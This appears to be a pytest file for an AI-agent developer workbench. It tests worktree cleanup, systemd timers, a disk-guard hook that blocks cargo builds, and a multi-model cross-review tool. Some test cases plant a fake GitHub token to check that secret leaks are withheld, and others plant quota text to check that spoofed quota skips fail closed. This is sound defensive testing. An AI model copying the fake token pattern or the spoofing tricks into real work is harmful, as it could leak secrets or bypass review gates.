        {"id": f"r::{wt_env}", "path": str(wt_env), "displayName": "merged-has-env", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_unmerged}", "path": str(wt_unmerged), "displayName": "unmerged-work", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
    ]
    _stub(
        orca_stub,
        NL.join([
            "#!/usr/bin/env python3",
            "import json, os, sys",
            "args = sys.argv[1:]",
            "if args == ['--help']:",
            "    print('orca worktree agent-context')",
            "    sys.exit(0)",
            f"wts = json.loads({json.dumps(json.dumps(wt_payload))})",
            "if args[:2] == ['worktree', 'list']:",
            "    print(json.dumps({'ok': True, 'result': {'worktrees': wts}}))",
            "elif args[:2] == ['worktree', 'ps']:",
            "    if os.environ.get('ORCA_PS_FAIL') == '1': sys.exit(1)",
            "    print(json.dumps({'ok': True, 'result': {'worktrees': [{'path': w['path'], 'liveTerminalCount': 0, 'agents': []} for w in wts]}}))",
            "elif args[:2] == ['worktree', 'rm']:",
            f"    with open({str(rm_log)!r}, 'a') as f: f.write(' '.join(args) + '\\n')",
            "    print(json.dumps({'ok': True, 'result': {'removed': True}}))",
            "else:",
            "    sys.exit(1)",
            "",
        ]),
    )

    sys.path.insert(0, str(REPO / "lib"))
    import wbclean

    # Fail closed when `orca worktree ps` fails
    os.environ["ORCA_PS_FAIL"] = "1"
    try:
        res_fail = wbclean.clean_orca_worktrees(orca_bin=str(orca_stub), min_age_hours=24.0, dry_run=False, now=now)
        assert not res_fail["removed"] and res_fail["errors"]
    finally:
        os.environ.pop("ORCA_PS_FAIL", None)

    res = wbclean.clean_orca_worktrees(orca_bin=str(orca_stub), min_age_hours=24.0, dry_run=False, now=now)
    assert [r["name"] for r in res["removed"]] == ["merged-old"], res
    reasons = {s["name"]: s["reason"] for s in res["skipped"]}
    assert reasons["merged-recent"] == "recent"
    assert reasons["merged-dirty"] == "dirty/ignored-files"
    assert reasons["merged-has-env"] == "dirty/ignored-files"
    assert reasons["unmerged-work"].startswith("unmerged")
    rm_calls = rm_log.read_text(encoding="utf-8")
    assert "--delete-branch" in rm_calls and "--force" not in rm_calls

    # Isolated tmp_dir cleanup: deletes stale .log file, NEVER deletes directories
    stale_log = fake_tmp / "factorio-run-old.log"
    stale_log.write_text("old log\n", encoding="utf-8")
    stale_dir = fake_tmp / "factorio-run-sandbox"
    stale_dir.mkdir()
    (stale_dir / "keep.txt").write_text("keep\n", encoding="utf-8")
    os.utime(stale_log, (old_ts, old_ts))
    os.utime(stale_dir, (old_ts, old_ts))

    # End-to-end install --systemd (with stub systemctl) installs & uninstalls wb-clean + vault-backup units
    sys_log = tmp_path / "systemctl.log"
    _stub(
        tmp_path / ".local" / "bin" / "systemctl",
        f"#!/usr/bin/env python3\nimport sys\nopen({str(sys_log)!r}, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n",
    )
    r_inst = subprocess.run([str(REPO / "install.sh"), "--systemd"], env=env, capture_output=True, text=True)
    assert r_inst.returncode == 0, r_inst.stdout + r_inst.stderr
    sd = tmp_path / ".config" / "systemd" / "user"
    for unit in ("vault-backup.service", "vault-backup.timer", "wb-clean.service", "wb-clean.timer"):
        assert (sd / unit).is_file(), f"missing systemd unit {unit}"
    assert "OnUnitActiveSec=1h" in (sd / "wb-clean.timer").read_text(encoding="utf-8")
    assert "wb-clean.timer" in sys_log.read_text(encoding="utf-8")

    r_cli = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-clean"), "--json"], env=env, capture_output=True, text=True)
    assert r_cli.returncode == 0, r_cli.stderr
    payload = json.loads(r_cli.stdout)
    assert "summary" in payload and "disk_used_pct" in payload["summary"]
    assert not stale_log.exists()
    assert (stale_dir / "keep.txt").exists()

    r_st = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert r_st.returncode == 0, r_st.stderr
    assert "## Disk & Cleanup" in r_st.stdout and "last manual run" in r_st.stdout, r_st.stdout

    # Uninstall removes both timers cleanly
    r_un = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert r_un.returncode == 0, r_un.stdout + r_un.stderr
    for unit in ("vault-backup.service", "vault-backup.timer", "wb-clean.service", "wb-clean.timer"):
        assert not (sd / unit).exists(), f"unit {unit} left behind after uninstall"

    # AGENTS.md has the merged worktree cleanup rule
    agents_md = (REPO / "AGENTS.md").read_text(encoding="utf-8")
    assert "wb-clean" in agents_md and "orca worktree rm" in agents_md


def test_disk_guard_blocks_cargo_on_low_disk_and_allows_cleanup(tmp_path: Path):
    env = _env(tmp_path)
    r_inst = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
    assert r_inst.returncode == 0, r_inst.stdout + r_inst.stderr
    hook = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "wait-guard.sh"

    agy_env = dict(env, WB_HOOK_ADAPTER="antigravity", WB_DISK_GUARD_MIN_FREE_GB="999999")
    for blocked_cmd in (
        "cargo test --workspace",
        "   nice -n 10 cargo build",
        "RUSTFLAGS=-Cdebuginfo=1 cargo build",
        "echo hi\ncargo clippy --all-targets",
        "WB_SKIP_DISK_GUARD=1 echo ok; cargo build",
        "factorio-run --timeout 600 blender -b scene.blend -P render.py",
    ):
        payload_agy = json.dumps({
            "hookEventName": "PreToolUse",
            "toolCall": {"name": "run_command", "args": {"CommandLine": blocked_cmd}},
        })
        r_agy = subprocess.run([str(hook)], input=payload_agy, env=agy_env, capture_output=True, text=True)
        assert r_agy.returncode == 0, r_agy.stderr
        agy_out = json.loads(r_agy.stdout)
        assert agy_out["decision"] == "deny" and "Disk critically low" in agy_out["reason"], (blocked_cmd, agy_out)

    codex_env = dict(env, WB_HOOK_ADAPTER="codex", WB_DISK_GUARD_MIN_FREE_GB="999999")
    payload_codex = json.dumps({
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "cargo build --release"},
    })
    r_codex = subprocess.run([str(hook)], input=payload_codex, env=codex_env, capture_output=True, text=True)
    assert r_codex.returncode == 2 or '"deny"' in r_codex.stdout or '"block"' in r_codex.stdout, (r_codex.returncode, r_codex.stdout, r_codex.stderr)
    assert "Disk critically low" in (r_codex.stdout + r_codex.stderr)

    # cargo clean and WB_SKIP_DISK_GUARD=1 must NEVER be blocked
    for ok_cmd in ("cargo clean", "WB_SKIP_DISK_GUARD=1 cargo test", "wb-clean --prune-worktrees"):
        pl = json.dumps({
            "hookEventName": "PreToolUse",
            "toolCall": {"name": "run_command", "args": {"CommandLine": ok_cmd}},
        })
        r_ok = subprocess.run([str(hook)], input=pl, env=agy_env, capture_output=True, text=True)
        assert r_ok.returncode == 0 and not r_ok.stdout.strip(), f"unexpected block for {ok_cmd}: {r_ok.stdout} {r_ok.stderr}"


def test_cross_review_parallel_codex_opus_quota_skip_and_fail_closed(tmp_path: Path):
    import time

    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    cr = str(tmp_path / ".local" / "bin" / "cross-review")
    rg = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "review-gate.sh")
    cr_state = tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "cross-review"

    plan = tmp_path / "plan.md"
    plan.write_text(
        NL.join([
            "# Plan mentioning quota traps",
            "ERROR: You\u2019ve hit your usage limit. Upgrade to Pro or try again at 8:46 PM.",
            "quota exceeded, rate limit, status 429, RESOURCE_EXHAUSTED, capacity",
            "",
        ]),
        encoding="utf-8",
    )

    # Routing checks (--dry-run): default codex+opus, Codex session antigravity+opus, Claude author codex+antigravity,
    # single-harness antigravity -> opus (including GEMINI_CLI=1), and --model claude-* -> opus.
    d_def = subprocess.run([cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"], env=env, capture_output=True, text=True)
    assert d_def.returncode == 0 and "reviewer=codex+opus" in d_def.stdout, d_def.stdout + d_def.stderr

    d_cdx = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="t1"), capture_output=True, text=True,
    )
    assert d_cdx.returncode == 0 and "reviewer=antigravity+opus" in d_cdx.stdout, d_cdx.stdout

    d_cl_env = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=dict(env, WB_AUTHOR_FAMILY="claude"), capture_output=True, text=True,
    )
    assert d_cl_env.returncode == 0 and "reviewer=codex+antigravity" in d_cl_env.stdout, d_cl_env.stdout

    d_cl_flag = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--author-family", "claude", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_cl_flag.returncode == 0 and "reviewer=codex+antigravity" in d_cl_flag.stdout, d_cl_flag.stdout

    # --author-family gemini strictly overrides leaked CODEX_THREAD_ID and CLAUDECODE env vars
    d_override = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--author-family", "gemini", "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="leaked", CLAUDECODE="1"), capture_output=True, text=True,
    )
    assert d_override.returncode == 0 and "reviewer=codex+opus" in d_override.stdout, d_override.stdout

    # Auto-detects active Claude model in ~/.gemini/antigravity-cli/settings.json without flags
    agy_cfg_dir = tmp_path / ".gemini" / "antigravity-cli"
    agy_cfg_dir.mkdir(parents=True, exist_ok=True)
    agy_settings_f = agy_cfg_dir / "settings.json"
    agy_settings_f.write_text(json.dumps({"model": "Claude Opus 5.5 (High)"}), encoding="utf-8")
    d_agy_claude = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_agy_claude.returncode == 0 and "reviewer=codex+antigravity" in d_agy_claude.stdout, d_agy_claude.stdout
    agy_settings_f.unlink()

    d_cl_model = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--model", "claude-opus-5-5-medium", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_cl_model.returncode == 0 and "reviewer=opus" in d_cl_model.stdout, d_cl_model.stdout

    only_agy_cfg = tmp_path / "only-agy.json"
    only_agy_cfg.write_text(json.dumps({"harnesses": ["antigravity"]}), encoding="utf-8")
    for extra_e in ({}, {"GEMINI_CLI": "1"}):
        d_oa = subprocess.run(
            [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
            env=dict(env, FACTORIO_WB_CONFIG=str(only_agy_cfg), **extra_e), capture_output=True, text=True,
        )
        assert d_oa.returncode == 0 and "reviewer=opus" in d_oa.stdout, d_oa.stdout

    # Configurable codex & agy stubs controlled via env vars for clean multi-scenario assertions
    codex_stub = NL.join([
        "#!/usr/bin/env python3",
        "import os, sys, time",
        "args = sys.argv[1:]",
        "mode = os.environ.get('STUB_CODEX_MODE', 'ok')",
        "if mode == 'bad_flag' and '--ignore-user-config' in args:",
        "    wait_pid = os.environ.get('STUB_AGY_SLEEP_PID')",
        "    if wait_pid:",
        "        t_end = time.time() + 5.0",
        "        while time.time() < t_end and not os.path.exists(wait_pid):",
        "            time.sleep(0.02)",
        "    sys.stderr.write(\"error: unexpected argument '--ignore-user-config' found\\n\")",
        "    sys.exit(2)",
        "prompt = sys.stdin.read()",
        "if os.environ.get('STUB_CODEX_ECHO', '1') == '1':",
        "    sys.stderr.write('OpenAI Codex v0.179.0\\n--------\\nworkdir: /tmp\\n--------\\nuser\\n' + prompt + '\\n')",
        "if mode == 'ok':",
        "    print('Verdict: OK\\nNo issues from codex.')",
        "    sys.exit(0)",
        "if mode == 'quota':",
        "    sys.stderr.write('ERROR: You\\u2019ve hit your usage limit. Upgrade to Pro or try again at 8:46 PM.\\n')",
        "    sys.exit(1)",
        "if mode == 'auth':",
        "    sys.stderr.write('ERROR: 401 Unauthorized: not logged in\\n')",
        "    sys.exit(1)",
        "if mode == 'crash':",
        "    sys.stderr.write('thinking\\nChecking quota exceeded and rate limit handling...\\nERROR: TLS handshake reset by peer\\n')",
        "    sys.exit(1)",
        "if mode == 'secret':",
        "    print('Verdict: OK\\nleaked ghp_' + 'B' * 28)",
        "    sys.exit(0)",
        "sys.exit(1)",
        "",
    ])
    agy_stub = NL.join([
        "#!/usr/bin/env python3",
        "import json, os, subprocess, sys, time",
        "args = sys.argv[1:]",
        "log = os.environ.get('STUB_AGY_ARGS_FILE')",
        "if log:",
        "    tmp = f'{log}.{os.getpid()}.tmp'",
        "    open(tmp, 'w').write(json.dumps(args))",
        "    os.replace(tmp, log)",
        "evt = json.loads(sys.stdin.readline())",
        "content = evt['message']['content']",
        "assert 'zero-tool' in content.lower() or 'do not call any tools' in content.lower(), content[:300]",
        "mode = os.environ.get('STUB_AGY_MODE', 'issues')",
        "if mode == 'sleep':",
        "    pid_file = os.environ['STUB_AGY_SLEEP_PID']",
        "    child = subprocess.Popen(['python3', '-c', 'import time; time.sleep(30)'])",
        "    open(pid_file, 'w').write(f'{os.getpid()},{child.pid}')",
        "    time.sleep(30)",
        "    sys.exit(0)",
        "cnt_file = os.environ.get('STUB_AGY_COUNT_FILE')",
        "attempt = 1",
        "if cnt_file:",
        "    attempt = (int(open(cnt_file).read()) + 1) if os.path.exists(cnt_file) else 1",
        "    open(cnt_file, 'w').write(str(attempt))",
        "if mode == 'issues':",
        "    resp, status, err = 'Verdict: ISSUES\\n- **Major:** fix x at a.py:10', 'SUCCESS', ''",
        "elif mode == 'ok':",
        "    resp, status, err = 'Verdict: OK\\nClean.', 'SUCCESS', ''",
        "elif mode == 'quota':",
        "    resp, status, err = '', 'ERROR', 'RESOURCE_EXHAUSTED: out of model quota'",
        "elif mode == 'empty_once':",
        "    resp = '' if attempt == 1 else 'Verdict: OK\\nRecovered on retry.'",
        "    status, err = 'SUCCESS', ''",
        "elif mode == 'empty_always':",
        "    resp, status, err = '   ', 'SUCCESS', ''",
        "else:",
        "    resp, status, err = '', 'ERROR', 'internal server failure'",
        "print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': status, 'response': resp, 'error': err}}))",
        "",
    ])
    _stub(tmp_path / ".local" / "bin" / "codex", codex_stub)
    _stub(tmp_path / ".local" / "bin" / "agy", agy_stub)

    # 1. Both codex (OK) + opus (ISSUES) succeed -> synthesized Verdict: ISSUES, both blocks, strict deny settings
    agy_args_f = tmp_path / "agy-opus-args.json"
    r1 = subprocess.run(
        [cr, "--kind", "plan", "--goal", "parallel check", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-both", STUB_CODEX_MODE="ok", STUB_AGY_MODE="issues", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r1.returncode == 0, r1.stdout + r1.stderr
    assert r1.stdout.startswith("Verdict: ISSUES"), r1.stdout
    assert "## Reviewer: codex" in r1.stdout and "## Reviewer: opus" in r1.stdout
    assert "reviewer=codex+opus" in r1.stdout
    opus_args = json.loads(agy_args_f.read_text(encoding="utf-8"))
    assert opus_args[opus_args.index("--model") + 1] == "claude-opus-5-5-high"
    agy_settings = json.loads(opus_args[opus_args.index("--settings") + 1])
    assert agy_settings["toolPermission"] == "strict"
    assert "command(*)" in agy_settings["permissions"]["deny"]
    assert "read_file(*)" in agy_settings["permissions"]["deny"]

    # 2. Codex hits usage limit (with curly apostrophe + prompt echo), Opus succeeds -> exit 0, unlocks review-gate
    r2 = subprocess.run(
        [cr, "--kind", "plan", "--goal", "codex quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-cdx-q", STUB_CODEX_MODE="quota", STUB_AGY_MODE="issues"),
        capture_output=True, text=True,
    )
    assert r2.returncode == 0, r2.stdout + r2.stderr
    assert "reviewer=opus" in r2.stdout and "skipped=codex(quota)" in r2.stdout
    assert "fix x at a.py:10" in (cr_state / "last-review.md").read_text(encoding="utf-8")
    gate_ok = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "s-cdx-q", "tool_name": "Bash", "tool_input": {"command": "gh issue create --title x"}}),
        env=env, capture_output=True, text=True,
    )
    assert gate_ok.stdout == ""

    # 3. Anti-spoofing (B1): prompt contains "ERROR: You've hit your usage limit" & "quota" & "429",
    #    Codex echoes prompt then fails with 401 OR generic crash -> MUST fail closed (exit 4), NO marker!
    for bad_mode, sess in (("auth", "s-spoof-auth"), ("crash", "s-spoof-crash")):
        r_bad = subprocess.run(
            [cr, "--probe-quota", "--kind", "plan", "--goal", "spoof test", "--file", str(plan)],
            env=dict(env, CLAUDE_SESSION_ID=sess, STUB_CODEX_MODE=bad_mode, STUB_AGY_MODE="ok"),
            capture_output=True, text=True,
        )
        assert r_bad.returncode == 4, (bad_mode, r_bad.stdout, r_bad.stderr)
        assert not (cr_state / f"{sess}.json").exists()

    # 4. Opus hits Antigravity quota, Codex succeeds -> exit 0, Verdict: OK
    r4 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "opus quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-opus-q", STUB_CODEX_MODE="ok", STUB_AGY_MODE="quota"),
        capture_output=True, text=True,
    )
    assert r4.returncode == 0, r4.stdout + r4.stderr
    assert r4.stdout.startswith("Verdict: OK")
    assert "reviewer=codex" in r4.stdout and "skipped=opus(quota)" in r4.stdout

    # 5a. Empty agy response once -> 1x retry recovers cleanly when Codex is quota-limited
    cnt_f = tmp_path / "agy-cnt.txt"
    r5a = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "retry empty", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-retry-ok", STUB_CODEX_MODE="quota", STUB_AGY_MODE="empty_once", STUB_AGY_COUNT_FILE=str(cnt_f)),
        capture_output=True, text=True,
    )
    assert r5a.returncode == 0 and "Recovered on retry." in r5a.stdout, r5a.stdout + r5a.stderr
    assert cnt_f.read_text(encoding="utf-8") == "2"

    # 5b. Empty agy response on retry too -> fails closed (exit 4), writes NO marker
    cnt_f.unlink()
    r5b = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "always empty", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-empty-fail", STUB_CODEX_MODE="quota", STUB_AGY_MODE="empty_always", STUB_AGY_COUNT_FILE=str(cnt_f)),
        capture_output=True, text=True,
    )
    assert r5b.returncode == 4
    assert not (cr_state / "s-empty-fail.json").exists()

    # 6. Both Codex and Opus hit quota -> exit 4, no marker
    r6 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "both quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-both-q", STUB_CODEX_MODE="quota", STUB_AGY_MODE="quota"),
        capture_output=True, text=True,
    )
    assert r6.returncode == 4
    assert not (cr_state / "s-both-q.json").exists()

    # 7. Codex leaks secret while Opus returns OK -> exit 3, withheld, no marker
    r7 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "secret leak", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-leak", STUB_CODEX_MODE="secret", STUB_AGY_MODE="ok"),
        capture_output=True, text=True,
    )
    assert r7.returncode == 3
    assert "ghp_" not in r7.stdout
    assert not (cr_state / "s-leak.json").exists()

    # 8. Fast abort + process-group kill (M4): Codex fails bad_flag immediately while Opus sleeps 30s with grandchild
    sleep_pid_f = tmp_path / "sleep.pids"
    t0 = time.monotonic()
    r8 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "fast abort", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-abort", STUB_CODEX_MODE="bad_flag", STUB_AGY_MODE="sleep", STUB_AGY_SLEEP_PID=str(sleep_pid_f)),
        capture_output=True, text=True,
    )
    elapsed = time.monotonic() - t0
    assert r8.returncode == 4 and "rejected a sandbox flag" in r8.stderr
    assert elapsed < 15.0, f"fast abort waited for sleeping sibling ({elapsed:.1f}s)"
    assert sleep_pid_f.exists(), "agy sleep stub did not record PIDs before early abort check"
    time.sleep(0.2)
    for pid_s in sleep_pid_f.read_text(encoding="utf-8").split(","):
        pid_i = int(pid_s)
        try:
            os.kill(pid_i, 0)
            stat_p = Path(f"/proc/{pid_i}/stat")
            is_zombie = stat_p.exists() and ") Z " in stat_p.read_text(encoding="utf-8", errors="replace")
            if not is_zombie:
                raise AssertionError(f"sibling process {pid_s} was not killed on early abort")
        except ProcessLookupError:
            pass

    # 9. Explicit --reviewer opus and --reviewer antigravity pin explicit claude-* and gemini-* models
    r9 = subprocess.run(
        [cr, "--probe-quota", "--reviewer", "opus", "--kind", "plan", "--goal", "single opus", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-single-opus", STUB_AGY_MODE="ok", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r9.returncode == 0 and r9.stdout.startswith("Verdict: OK")
    assert "reviewer=opus " in r9.stdout and "## Reviewer:" not in r9.stdout
    assert json.loads(agy_args_f.read_text(encoding="utf-8"))[json.loads(agy_args_f.read_text(encoding="utf-8")).index("--model") + 1] == "claude-opus-5-5-high"

    r10 = subprocess.run(
        [cr, "--probe-quota", "--reviewer", "antigravity", "--kind", "plan", "--goal", "single gemini", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-single-gem", STUB_AGY_MODE="ok", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r10.returncode == 0 and r10.stdout.startswith("Verdict: OK")
    gem_args = json.loads(agy_args_f.read_text(encoding="utf-8"))
    assert gem_args[gem_args.index("--model") + 1] == "gemini-4-carbon-high"
import shutil as _shutil_g;REAL_GIT=_shutil_g.which("git")or "git"
def _g(git_bin,repo_p,env_d,*gargs):return subprocess.run([git_bin,"-C",str(repo_p),*gargs],env=env_d,check=True)
def _gac(repo_p,env_d,msg,*paths):_g(REAL_GIT,repo_p,env_d,"add",*(paths or(".",)));_g(REAL_GIT,repo_p,env_d,"commit","-q","-m",msg)
def _stub_cdx_ok(h):
    _stub(h/".local"/"bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n")
def _run_ok(cmd,env_d,**kw):return subprocess.run(cmd,env=env_d,check=True,**kw)
def _run_t(cmd,env_d,**kw):return subprocess.run(cmd,env=env_d,capture_output=True,text=True,**kw)
def _ec(h):e=_env(h);e["CODEX_HOME"]=str(h/".codex");return e
def _inst_ok(env_d):return subprocess.run([str(REPO/"install.sh")],env=env_d,check=True,capture_output=True)
def _init_bare(b_p,env_d):return subprocess.run([REAL_GIT,"init","--bare","-q","-b","main",str(b_p)],env=env_d,check=True)
def _setup_repo_cfg(r_p,b_p,env_d):_g(REAL_GIT,r_p,env_d,"config","user.email","t@example.com");_g(REAL_GIT,r_p,env_d,"config","user.name","T");_g(REAL_GIT,r_p,env_d,"remote","add","origin",str(b_p))
def _rc0(cmd,env_d,**kw):kw.setdefault("capture_output",True);return subprocess.run(cmd,env=env_d,**kw).returncode==0
def _lbin(h,name):return str(h/".local"/"bin"/name)
def _push_seed(r_p,env_d,br="main"):_run_ok([REAL_GIT,"-C",str(r_p),"push","-q","-u","origin",br],dict(env_d,REVIEW_SKIP="seed"))
def test_w1_visual_cross_review_markers_cooldowns_and_agents_budget(tmp_path:Path):
 import time;agents_path=REPO/"AGENTS.md";agents_text=agents_path.read_text();agents_lines=agents_text.splitlines();agents_bytes=len(agents_text.encode("utf-8"));assert len(agents_lines)<=65,f"AGENTS.md has {len(agents_lines)} lines (> 65)";assert agents_bytes<=4096,f"AGENTS.md is {agents_bytes} bytes (> 4096)";assert "Codex" in agents_text and "Carbon" in agents_text;assert "--kind visual" in agents_text;env=_env(tmp_path);_inst_ok(env);cr=_lbin(tmp_path,"cross-review");wbs=_lbin(tmp_path,"wb-status");import struct;import zlib
 def _png_chunk(tag:bytes,data:bytes)->bytes:return struct.pack(">I",len(data))+tag+data+struct.pack(">I",zlib.crc32(tag+data)&0xFFFFFFFF)
 png_bytes=(b"\x89PNG\r\n\x1a\n"+_png_chunk(b"IHDR",struct.pack(">IIBBBBB",1,1,8,2,0,0,0))+_png_chunk(b"IDAT",zlib.compress(b"\x00\x13\x4b\xa7"))+_png_chunk(b"IEND",b""));ref_png=tmp_path/"northstar_ash.png";cand_png=tmp_path/"bevy_bay_slice.png";ref_png.write_bytes(png_bytes);cand_png.write_bytes(png_bytes);bad_png=tmp_path/"not_an_image.png"
 bad_png.write_text("plain text disguised as png");sym_png=tmp_path/"sym_cand.png";sym_png.symlink_to(cand_png);codex_log=tmp_path/"codex-invocations.jsonl";agy_log=tmp_path/"agy-invocations.jsonl";codex_stub=NL.join(["#!/usr/bin/env python3","import json, os, sys","args = sys.argv[1:]","prompt = sys.stdin.read()","cwd_files = sorted(os.listdir('.'))","is_reg = {f: (os.path.isfile(f) and not os.path.islink(f)) for f in cwd_files}","log = os.environ.get('W1_CODEX_LOG')","if log:","    with open(log, 'a', encoding='utf-8') as f:","        f.write(json.dumps({'args': args, 'cwd_files': cwd_files, 'is_reg': is_reg, 'prompt': prompt}) + '\\n')","mode = os.environ.get('W1_CODEX_MODE', 'ok')","if mode == 'ok':","    print('Verdict: OK\\nVisual & code parity verified.')","    sys.exit(0)","if mode == 'issues_major':","    print('Verdict: ISSUES\\n### Major\\n- Fix roughness at shader.wgsl:12')","    sys.exit(0)","if mode == 'issues_blocker':","    print('Verdict: ISSUES\\n### Blocker\\n- Unbound uniform at shader.wgsl:44')","    sys.exit(0)","if mode == 'quota_clock':","    sys.stderr.write('ERROR: You hit your usage limit. Try again at 8:46 PM.\\n')","    sys.exit(1)","sys.exit(1)","",])
 agy_stub=NL.join(["#!/usr/bin/env python3","import json, os, sys","args = sys.argv[1:]","evt = json.loads(sys.stdin.readline())","model = args[args.index('--model') + 1] if '--model' in args else ''","log = os.environ.get('W1_AGY_LOG')","if log:","    with open(log, 'a', encoding='utf-8') as f:","        f.write(json.dumps({'args': args, 'model': model}) + '\\n')","is_opus = 'claude' in model or 'opus' in model","mode = os.environ.get('W1_OPUS_MODE' if is_opus else 'W1_GEMINI_MODE', 'ok')","if mode == 'ok':","    resp, st, err = 'Verdict: OK\\nClean.', 'SUCCESS', ''","elif mode == 'quota_95h':","    resp, st, err = '', 'ERROR', 'Third-party quota reached. Please switch to Gemini models or upgrade your subscription to increase your limits. Resets in 95h14m12s.'","    print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': st, 'response': resp, 'error': err}}))","    sys.exit(3)","else:","    resp, st, err = 'Verdict: ISSUES\\n### Blocker\\n- Broken invariant', 'SUCCESS', ''","print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': st, 'response': resp, 'error': err}}))","",])
 _stub(tmp_path/".local/bin"/"codex",codex_stub);_stub(tmp_path/".local/bin"/"agy",agy_stub);base_env=dict(env,W1_CODEX_LOG=str(codex_log),W1_AGY_LOG=str(agy_log));r_no_img=_run_t([cr,"--kind","visual","--goal","check look"],base_env);assert r_no_img.returncode==2;r_wrong_kind=_run_t([cr,"--kind","plan","--goal","g","--image",str(cand_png)],base_env);assert r_wrong_kind.returncode==2;r_sym=_run_t([cr,"--kind","visual","--goal","g","--image",str(sym_png)],base_env);assert r_sym.returncode==2 and "symlink" in r_sym.stderr.lower();r_bad_magic=_run_t([cr,"--kind","visual","--goal","g","--image",str(bad_png)],base_env);assert r_bad_magic.returncode==2
 for txt_rev in("opus","antigravity","claude","gemini"):r_txt=subprocess.run([cr,"--kind","visual","--goal","g","--image",str(cand_png),"--reviewer",txt_rev],env=base_env,capture_output=True,text=True,);assert r_txt.returncode==2,(txt_rev,r_txt.stdout,r_txt.stderr)
 r_from_cdx=subprocess.run([cr,"--kind","visual","--goal","g","--image",str(cand_png)],env=dict(base_env,CODEX_THREAD_ID="t1"),capture_output=True,text=True,);assert r_from_cdx.returncode==2;r_vis=subprocess.run([cr,"--kind","visual","--goal","Verify Ash Break parity","--ref",str(ref_png),"--image",str(cand_png)],env=base_env,capture_output=True,text=True,);assert r_vis.returncode==0,r_vis.stdout+r_vis.stderr;assert not agy_log.exists(),"text-only agy/opus must not be spawned on --kind visual";vis_calls=[json.loads(ln)for ln in codex_log.read_text().splitlines()if ln.strip()];assert len(vis_calls)==1;vc=vis_calls[0];assert "01_REFERENCE.png" in vc["cwd_files"];assert "02_CANDIDATE.png" in vc["cwd_files"];assert vc["is_reg"]["01_REFERENCE.png"]is True;assert vc["is_reg"]["02_CANDIDATE.png"]is True;c_args=vc["args"];i_indices=[idx for idx,tok in enumerate(c_args)if tok=="-i"];assert[c_args[idx+1]for idx in i_indices]==["01_REFERENCE.png","02_CANDIDATE.png",]
 for expected_term in("REFERENCE","CANDIDATE","value distribution","silhouette","HUD"):assert expected_term.lower()in vc["prompt"].lower()
